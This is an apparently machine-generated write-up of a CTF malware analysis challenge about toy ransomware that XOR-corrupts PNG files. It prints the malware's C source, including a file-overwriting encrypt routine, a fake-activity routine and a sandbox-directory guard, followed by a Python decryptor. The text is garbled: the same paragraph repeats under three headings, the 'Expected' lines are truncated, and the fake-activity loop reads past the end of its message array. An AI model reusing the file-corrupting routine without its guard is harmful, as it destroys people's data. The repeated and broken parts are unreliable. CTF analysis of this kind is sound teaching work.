# J3ala Ware 483 - Malware Analysis Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-92734358F3B30309`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/J3ala Ware/readme.md
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/J3ala%20Ware/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

God I'm an idiot. This is the third malware I get tricked into executing it. I lost all of my really important documents. Can you please help me get them back? (Note: Although this is a malware analysis task, this file is totally secure and indeed try executing it. Some antiviruses will maybe flag it as a malware, but, once again, its totally secure to execute it and analyse it.)

## Concept

God I'm an idiot. This is the third malware I get tricked into executing it. I lost all of my really important documents. Can you please help me get them back? (Note: Although this is a malware analysis task, this file is totally secure and indeed try executing it. Some antiviruses will maybe flag it as a malware, but, once again, its totally secure to execute it and analyse it.)

## Objective

Reproduce the documented solution for J3ala Ware 483 - Malware Analysis Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Initial Analysis (command 3)
- Note

## Tools

python, file

## Phases

### analysis: Initial Analysis

For this challenge, the players were given a zip file. Upon extraction, we're presented with a bunch of files. First, we see the victim files directory which contains a bunch of corrupted pngs and a HACKED.txt file that says You're hacked! Send money to securinets Insat or forget about your silly cat files. Going over to the sandbox folder, we're presented with the Malware executable and a test png file. Executing the malware will corrupt the file and leave a text like in the victim's directory.

```c
void xor_encrypt(const char* filename) {
    FILE *file = fopen(filename, "rb+");
    if (!file) {
        perror("Failed to open file for encryption");
        return;
    }

    fseek(file, 0, SEEK_END);
    long filesize = ftell(file);
    rewind(file);

    if (filesize < 2) {
        fclose(file);
        return;
    }

    unsigned char* buffer = (unsigned char*)malloc(filesize);
    if (!buffer) {
        perror("Memory allocation failed");
        fclose(file);
        return;
    }

    fread(buffer, 1, filesize, file);

    for (long i = 0; i < filesize - 1; i++) {
        buffer[i] ^= buffer[i + 1];
    }

    rewind(file);
    fwrite(buffer, 1, filesize, file);
    fclose(file);
    free(buffer);
}
```

**Expected:** we see the victim files directory which contains a bunch of corrupted pngs and a HACKED.

### analysis: Initial Analysis (command 2)

For this challenge, the players were given a zip file. Upon extraction, we're presented with a bunch of files. First, we see the victim files directory which contains a bunch of corrupted pngs and a HACKED.txt file that says You're hacked! Send money to securinets Insat or forget about your silly cat files. Going over to the sandbox folder, we're presented with the Malware executable and a test png file. Executing the malware will corrupt the file and leave a text like in the victim's directory.

```c
void fake_activity() {
    const char* fake_messages[] = {
        "Sending money to your bank account...",
        "+10000 credit points",
        "+99999$, Enjoy your Fortnite battle pass."
    };

    for (int i = 0; i < 4; i++) {
        printf("%s\n", fake_messages[i]);
        Sleep(2000);
    }
}
```

**Expected:** we see the victim files directory which contains a bunch of corrupted pngs and a HACKED.

### analysis: Initial Analysis (command 3)

For this challenge, the players were given a zip file. Upon extraction, we're presented with a bunch of files. First, we see the victim files directory which contains a bunch of corrupted pngs and a HACKED.txt file that says You're hacked! Send money to securinets Insat or forget about your silly cat files. Going over to the sandbox folder, we're presented with the Malware executable and a test png file. Executing the malware will corrupt the file and leave a text like in the victim's directory.

```py
import os

def xor_decrypt(input_filepath, output_filepath):
    try:
        with open(input_filepath, 'rb') as infile:
            filesize = os.path.getsize(input_filepath)
            
            buffer = bytearray(infile.read())

            for i in range(filesize - 2, -1, -1):
                buffer[i] ^= buffer[i + 1]

        with open(output_filepath, 'wb') as outfile:
            outfile.write(buffer)

        print(f"Decryption successful. Output written to {output_filepath}")

    except FileNotFoundError:
        print("Failed to open input file")
    except Exception as e:
        print(f"An error occurred: {e}")

if __name__ == "__main__":
    input_filepath = input("Enter the path of the file to decrypt: ")
    output_filepath = input("Enter the path for the decrypted output file: ")

    xor_decrypt(input_filepath, output_filepath)
```

**Expected:** we see the victim files directory which contains a bunch of corrupted pngs and a HACKED.

### analysis: Note

If you're wondering about this function: Its purpose is protecting you, the player, in case this malware was executed in a directory other than the sandbox. Please note that you're responsible for your own actions if you decide to remove that function and compile the malware.

```c
int verify_directory() {
    char cwd[PATH_MAX];
    if (_getcwd(cwd, sizeof(cwd)) != NULL) {
        char* dirname = strrchr(cwd, '\\');
        if (dirname != NULL) {
            dirname++;
            if (strcmp(dirname, "sandbox") == 0) {
                return 1;
            }
        }
    } else {
        perror("Failed to get current working directory");
    }
    return 0;
}
```

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/J3ala Ware/readme.md`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/J3ala%20Ware/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
